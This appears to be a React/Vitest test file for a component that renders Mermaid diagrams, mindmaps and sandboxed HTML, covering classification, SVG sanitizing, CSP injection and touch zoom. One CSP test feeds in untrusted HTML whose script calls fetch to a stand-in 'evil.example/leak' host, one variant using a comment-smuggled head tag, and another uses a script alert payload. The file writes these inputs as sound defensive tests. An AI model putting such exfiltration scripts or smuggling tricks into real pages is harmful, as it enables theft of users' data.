import { act } from 'react'
import { createRoot } from 'react-dom/client'
import { describe, expect, it } from 'vitest'
import { buildSandboxedHtml, classifyVisualBlock, RichVisualBlock, sanitizeSvg } from './RichVisualBlock'
import { MermaidCanvas } from './DiagramControls'
import { buildMindmapSvgString, layoutMindmap, MindmapCanvas, parseMermaidMindmap } from './MindmapCanvas'
import { Prose } from './Prose'

function makePointerEvent(
  type: 'pointerdown' | 'pointermove' | 'pointerup' | 'pointercancel',
  opts: { pointerId: number; pointerType?: string; clientX: number; clientY: number; button?: number },
): MouseEvent {
  const ev = new MouseEvent(type, {
    bubbles: true,
    cancelable: true,
    clientX: opts.clientX,
    clientY: opts.clientY,
    button: opts.button ?? 0,
  })
  Object.defineProperties(ev, {
    pointerId: { value: opts.pointerId, configurable: true },
    pointerType: { value: opts.pointerType ?? 'touch', configurable: true },
  })
  return ev
}



describe('RichVisualBlock helpers', () => {
  it('classifies mermaid, mindmap, svg, visual-html, and visual vs plain html blocks', () => {
    expect(classifyVisualBlock('mermaid', 'flowchart TD\nA-->B')).toEqual({ kind: 'mermaid', autoPreview: true })
    expect(classifyVisualBlock('mindmap', 'root((AI))')).toEqual({ kind: 'mermaid', autoPreview: true })
    expect(classifyVisualBlock('visual-html', '<div>Card</div>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('svg', '<svg><circle /></svg>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('html', '<p>hello</p>')).toEqual({ kind: 'html', autoPreview: false })
    expect(classifyVisualBlock('html', '<!doctype html><html><body><svg></svg></body></html>')).toEqual({ kind: 'html', autoPreview: true })
    expect(classifyVisualBlock('python', 'print(1)')).toBeNull()
  })

  it('wraps sandboxed html with strict no-network CSP and height reporter', () => {
    const out = buildSandboxedHtml('<svg><rect width="10" height="10"/></svg>', 'svg', 'test-frame', false)
    expect(out).toContain("default-src 'none'")
    expect(out).toContain('mx-visual-height')
    expect(out).toContain('<svg><rect width="10" height="10"/></svg>')
  })

  it('preserves Mermaid foreignObject text labels while stripping script tags', () => {
    const raw =
      '<svg xmlns="http://www.w3.org/2000/svg"><g><foreignObject width="120" height="32"><div xmlns="http://www.w3.org/1999/xhtml"><span class="nodeLabel"><p>AI应用开发</p></span><script>alert(1)</script></div></foreignObject></g></svg>'
    const clean = sanitizeSvg(raw)
    expect(clean).toContain('AI应用开发')
    expect(clean).not.toContain('<script')
  })

  it('parses indented Mermaid mindmap into an editorial horizontal tree and exports clean SVG', () => {
    const src = `mindmap\n  root((AI应用开发))\n    主干一 业务问题\n      投标系统\n        文档可信抽取\n    主干二 数据与证据\n      文档解析`
    const tree = parseMermaidMindmap(src)
    expect(tree).not.toBeNull()
    expect(tree!.label).toBe('AI应用开发')
    expect(tree!.children.map(c => c.label)).toEqual(['主干一 业务问题', '主干二 数据与证据'])
    expect(tree!.children[0].children[0].children[0].label).toBe('文档可信抽取')
    const svg = buildMindmapSvgString(tree!, new Set(), false, 'balanced')
    expect(svg).toContain('<svg ')
    expect(svg).toContain('AI应用开发')
    expect(svg).toContain('文档可信抽取')
    const balanced = layoutMindmap(tree!, new Set(), 'balanced')
    expect(balanced.nodes.some(n => n.side === -1)).toBe(true)
    expect(balanced.nodes.some(n => n.side === 1)).toBe(true)
    const rightOnly = layoutMindmap(tree!, new Set(), 'right')
    expect(rightOnly.nodes.every(n => n.side >= 0)).toBe(true)
  })

  it('marks its root container with data-no-recall-hotkeys to protect embedded controls from recall shortcuts', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    act(() => {
      root.render(
        <RichVisualBlock lang="html" code="<p>hello</p>" kind="html" autoPreview={false}>
          <code>{'<p>hello</p>'}</code>
        </RichVisualBlock>,
      )
    })
    const tabBtn = host.querySelector('button[role="tab"]')!
    expect(tabBtn.closest('[data-no-recall-hotkeys]')).not.toBeNull()
    act(() => root.unmount())
    host.remove()
  })

  it('keeps embedded MindmapCanvas mounted across Prose callback prop and streaming changes', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    const md = [
      '```mindmap',
      'mindmap',
      '  root((上下文工程))',
      '    状态管理',
      '      交接记录',
      '```',
      '',
      '继续输出的流式段落…',
    ].join('\n')

    act(() => {
      root.render(
        <Prose streaming={false} onOpenMaterial={() => {}}>
          {md}
        </Prose>,
      )
    })

    const svgBefore = host.querySelector('svg')
    expect(svgBefore).not.toBeNull()

    // Simulate CoachPage re-rendering every streaming token with fresh callback references
    act(() => {
      root.render(
        <Prose streaming={false} onOpenMaterial={() => {}}>
          {md}
        </Prose>,
      )
    })

    const svgAfter = host.querySelector('svg')
    expect(svgAfter).toBe(svgBefore)

    act(() => root.unmount())
    host.remove()
  })

  it('always injects an active, uncommented CSP meta tag before untrusted HTML', () => {
    const bareDoctype = buildSandboxedHtml(
      '<!doctype html><div>hi</div><script>fetch("https://evil.example/leak")</script>',
      'visual-html', 'f-bare', false,
    )
    expect(bareDoctype).toMatch(/^<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'/)
    expect(bareDoctype.indexOf('Content-Security-Policy')).toBeLessThan(bareDoctype.indexOf('<script>'))

    const commentSmuggle = buildSandboxedHtml(
      '<!doctype html><!--<head>--><script>fetch("https://evil.example/leak")</script>',
      'visual-html', 'f-comment', true,
    )
    expect(commentSmuggle).toMatch(/^<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'/)
    expect(commentSmuggle).not.toContain('<!--<head><meta')
    expect(commentSmuggle.indexOf('Content-Security-Policy')).toBeLessThan(commentSmuggle.indexOf('<script>'))
  })

  it('MindmapCanvas renders floating zoom controls and supports button zoom + 2-finger touch pinch', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const tree = parseMermaidMindmap('mindmap\n  root((深度学习))\n    反向传播\n    注意力机制')!
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    try {
      act(() => {
        root.render(
          <MindmapCanvas
            root={tree}
            dark={false}
            collapsedIds={new Set()}
            onToggleCollapse={() => {}}
          />,
        )
      })

      const zoomOutBtn = host.querySelector<HTMLButtonElement>('button[aria-label="缩小"]')!
      const fitBtn = host.querySelector<HTMLButtonElement>('button[aria-label="适应屏幕"]')!
      const zoomInBtn = host.querySelector<HTMLButtonElement>('button[aria-label="放大"]')!
      expect(zoomOutBtn).not.toBeNull()
      expect(fitBtn).not.toBeNull()
      expect(zoomInBtn).not.toBeNull()

      const readPct = () => Number.parseInt((fitBtn.textContent || '0').replace('%', ''), 10)
      const initialPct = readPct()
      expect(initialPct).toBeGreaterThan(0)

      act(() => { zoomInBtn.click() })
      const zoomedInPct = readPct()
      expect(zoomedInPct).toBeGreaterThan(initialPct)

      act(() => { zoomOutBtn.click() })
      expect(readPct()).toBeLessThan(zoomedInPct)

      act(() => { fitBtn.click() })
      expect(readPct()).toBe(initialPct)

      // 2-finger touch pinch spreading apart increases scale
      const viewport = host.querySelector<HTMLDivElement>('div[class*="viewport"]')!
      viewport.getBoundingClientRect = () => ({
        left: 0,
        top: 0,
        right: 720,
        bottom: 440,
        width: 720,
        height: 440,
        x: 0,
        y: 0,
        toJSON: () => ({}),
      })

      act(() => {
        viewport.dispatchEvent(makePointerEvent('pointerdown', { pointerId: 1, clientX: 200, clientY: 200 }))
        viewport.dispatchEvent(makePointerEvent('pointerdown', { pointerId: 2, clientX: 300, clientY: 200 }))
        viewport.dispatchEvent(makePointerEvent('pointermove', { pointerId: 2, clientX: 400, clientY: 200 }))
      })
      const pinchedPct = readPct()
      expect(pinchedPct).toBeGreaterThan(initialPct)

      // Lifting one finger re-anchors seamlessly to 1-finger pan without jumping or throwing
      const gBeforePan = host.querySelector<SVGGElement>('svg > g')!.getAttribute('transform')!
      act(() => {
        viewport.dispatchEvent(makePointerEvent('pointerup', { pointerId: 2, clientX: 400, clientY: 200 }))
        viewport.dispatchEvent(makePointerEvent('pointermove', { pointerId: 1, clientX: 240, clientY: 220 }))
        viewport.dispatchEvent(makePointerEvent('pointerup', { pointerId: 1, clientX: 240, clientY: 220 }))
      })
      const gAfterPan = host.querySelector<SVGGElement>('svg > g')!.getAttribute('transform')!
      expect(gAfterPan).not.toBe(gBeforePan)
    } finally {
      act(() => root.unmount())
      host.remove()
    }
  })

  it('MermaidCanvas supports floating zoom buttons, 1-finger touch pan, and 2-finger pinch zoom', () => {
    Object.assign(globalThis, { IS_REACT_ACT_ENVIRONMENT: true })
    const host = document.createElement('div')
    document.body.appendChild(host)
    const root = createRoot(host)
    try {
      act(() => {
        root.render(<MermaidCanvas svg='<svg viewBox="0 0 200 100"><rect width="200" height="100" /></svg>' />)
      })

      const canvas = host.querySelector<HTMLDivElement>('div[aria-label="图表画布"]')!
      const zoomOutBtn = host.querySelector<HTMLButtonElement>('button[aria-label="缩小"]')!
      const fitBtn = host.querySelector<HTMLButtonElement>('button[aria-label="适应屏幕"]')!
      const zoomInBtn = host.querySelector<HTMLButtonElement>('button[aria-label="放大"]')!
      expect(canvas).not.toBeNull()
      expect(fitBtn.textContent).toBe('100%')

      canvas.getBoundingClientRect = () => ({
        left: 0,
        top: 0,
        right: 600,
        bottom: 360,
        width: 600,
        height: 360,
        x: 0,
        y: 0,
        toJSON: () => ({}),
      })

      // Button zoom in / out / reset
      act(() => { zoomInBtn.click() })
      const afterIn = Number.parseInt(fitBtn.textContent!.replace('%', ''), 10)
      expect(afterIn).toBeGreaterThan(100)

      act(() => { zoomOutBtn.click() })
      expect(Number.parseInt(fitBtn.textContent!.replace('%', ''), 10)).toBeLessThan(afterIn)

      act(() => { fitBtn.click() })
      expect(fitBtn.textContent).toBe('100%')

      // 1-finger touch pan using clientX/clientY (no movementX/movementY dependency)
      const layer = canvas.firstElementChild as HTMLDivElement
      expect(layer.style.transform).toContain('translate(0px, 0px)')
      act(() => {
        canvas.dispatchEvent(makePointerEvent('pointerdown', { pointerId: 10, clientX: 100, clientY: 100 }))
        canvas.dispatchEvent(makePointerEvent('pointermove', { pointerId: 10, clientX: 145, clientY: 130 }))
        canvas.dispatchEvent(makePointerEvent('pointerup', { pointerId: 10, clientX: 145, clientY: 130 }))
      })
      expect(layer.style.transform).toContain('translate(45px, 30px)')

      // 2-finger pinch zoom spreads fingers apart -> scale increases > 100%
      act(() => {
        canvas.dispatchEvent(makePointerEvent('pointerdown', { pointerId: 11, clientX: 200, clientY: 180 }))
        canvas.dispatchEvent(makePointerEvent('pointerdown', { pointerId: 12, clientX: 300, clientY: 180 }))
        canvas.dispatchEvent(makePointerEvent('pointermove', { pointerId: 12, clientX: 400, clientY: 180 }))
        canvas.dispatchEvent(makePointerEvent('pointerup', { pointerId: 12, clientX: 400, clientY: 180 }))
        canvas.dispatchEvent(makePointerEvent('pointerup', { pointerId: 11, clientX: 200, clientY: 180 }))
      })
      const afterPinch = Number.parseInt(fitBtn.textContent!.replace('%', ''), 10)
      expect(afterPinch).toBeGreaterThan(150)
    } finally {
      act(() => root.unmount())
      host.remove()
    }
  })
})
